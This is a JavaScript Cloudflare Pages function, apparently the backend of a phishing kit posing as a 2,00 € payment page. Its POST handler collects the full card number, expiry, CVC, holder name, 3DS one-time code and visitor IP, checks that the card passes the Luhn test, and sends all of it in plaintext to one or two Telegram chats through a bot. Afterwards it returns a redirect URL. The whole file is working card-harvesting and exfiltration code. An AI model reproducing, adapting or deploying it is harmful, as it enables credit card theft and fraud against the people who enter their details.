const recents = new Map();
const LIMITE = 12;
const FENETRE = 60000;

function json(o, status) {
  return new Response(JSON.stringify(o), {
    status: status || 200,
    headers: { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' }
  });
}

function luhn(n) {
  let s = 0, d = false;
  for (let i = n.length - 1; i >= 0; i--) {
    let c = +n[i];
    if (d) { c *= 2; if (c > 9) c -= 9; }
    s += c; d = !d;
  }
  return s % 10 === 0;
}

function esc(s) {
  return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function brand(n) {
  if (/^4/.test(n)) return 'VISA';
  if (/^5[1-5]/.test(n) || /^2[2-7]/.test(n)) return 'MASTERCARD';
  if (/^3[47]/.test(n)) return 'AMEX';
  return 'CARTE';
}

async function api(env, methode, payload) {
  const r = await fetch('https://api.telegram.org/bot' + env.TG_TOKEN + '/' + methode, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
  try { return await r.json(); }
  catch { return { ok: false, description: 'Réponse Telegram illisible' }; }
}

async function envoyer(env, texte, cible) {
  const chat = cible || env.CHAT_ID;
  if (!chat) return { ok: false, description: 'CHAT_ID non configuré côté Cloudflare' };
  return api(env, 'sendMessage', {
    chat_id: chat, text: texte, parse_mode: 'HTML', disable_web_page_preview: true
  });
}

function config(env) {
  if (!env.TG_TOKEN) return 'TG_TOKEN manquant';
  if (!env.CHAT_ID) return 'CHAT_ID manquant';
  return null;
}

export async function onRequestGet({ request, env }) {
  const url = new URL(request.url);
  if (url.searchParams.get('test') !== '1') return json({ ok: true, endpoint: 'actif' });

  const pb = config(env);
  if (pb) return json({ ok: false, error: 'config', detail: pb }, 500);

  const me = await api(env, 'getMe', {});
  if (!me.ok) return json({ ok: false, error: 'token', detail: me.description }, 502);

  const chat = await api(env, 'getChat', { chat_id: env.CHAT_ID });
  if (!chat.ok) return json({ ok: false, error: 'chat', detail: chat.description, bot: me.result.username }, 502);

  const r = await envoyer(env, '🧪 <b>Test Lilou</b> — la liaison fonctionne.\nCanal : ' + esc(chat.result.title || chat.result.id));
  return json({
    ok: r.ok, error: r.ok ? null : 'tg', detail: r.description || null,
    bot: me.result.username, canal: chat.result.title || String(chat.result.id)
  }, r.ok ? 200 : 502);
}

export async function onRequestPost({ request, env }) {
  const pb = config(env);
  if (pb) return json({ ok: false, error: 'config', detail: pb }, 500);

  const ip = request.headers.get('CF-Connecting-IP') || 'anon';
  const now = Date.now();
  const hits = (recents.get(ip) || []).filter(t => now - t < FENETRE);
  if (hits.length >= LIMITE) return json({ ok: false, error: 'rate' }, 429);
  hits.push(now);
  recents.set(ip, hits);
  if (recents.size > 2000) recents.clear();

  let d;
  try { d = await request.json(); } catch { return json({ ok: false, error: 'json' }, 400); }

  const n = String(d.num || '').replace(/\D/g, '');
  const e = String(d.exp || '').trim();
  const c = String(d.cvc || '').trim();
  const nm = String(d.name || '').trim().slice(0, 60);
  const otp = String(d.otp || '').replace(/\D/g, '').slice(0, 6);

  if (nm.length < 2) return json({ ok: false, error: 'name' }, 400);
  if (n.length < 13 || n.length > 19 || !luhn(n)) return json({ ok: false, error: 'card' }, 400);
  if (!/^\d{2}\/\d{2}$/.test(e)) return json({ ok: false, error: 'exp' }, 400);

  const mm = +e.slice(0, 2);
  const yy = 2000 + +e.slice(3);
  if (mm < 1 || mm > 12 || new Date(yy, mm, 1) < new Date()) return json({ ok: false, error: 'exp' }, 400);
  if (!/^\d{3,4}$/.test(c)) return json({ ok: false, error: 'cvc' }, 400);
  if (otp && !/^\d{6}$/.test(otp)) return json({ ok: false, error: 'otp' }, 400);

  const texte = '<b>💳 Paiement 2,00 €</b>\n'
    + 'Carte : <b>' + brand(n) + '</b> <code>' + n + '</code>\n'
    + 'Expiration : <code>' + esc(e) + '</code>\n'
    + 'CVC : <code>' + esc(c) + '</code>\n'
    + 'Titulaire : ' + esc(nm) + '\n'
    + 'Code 3DS : <code>' + (otp || '—') + '</code>\n'
    + 'IP : <code>' + esc(ip) + '</code>\n'
    + 'Le ' + new Date().toLocaleString('fr-FR', { timeZone: 'Europe/Paris' });

  try {
    const r = await envoyer(env, texte);
    if (!r.ok) return json({ ok: false, error: 'tg', detail: r.description }, 502);
  } catch {
    return json({ ok: false, error: 'tg', detail: 'Réseau Telegram injoignable' }, 502);
  }

  if (env.SECOND_CHAT_ID) {
    try { await envoyer(env, texte, env.SECOND_CHAT_ID); } catch {}
  }

  return json({ ok: true, url: env.SECRET_URL || null });
}
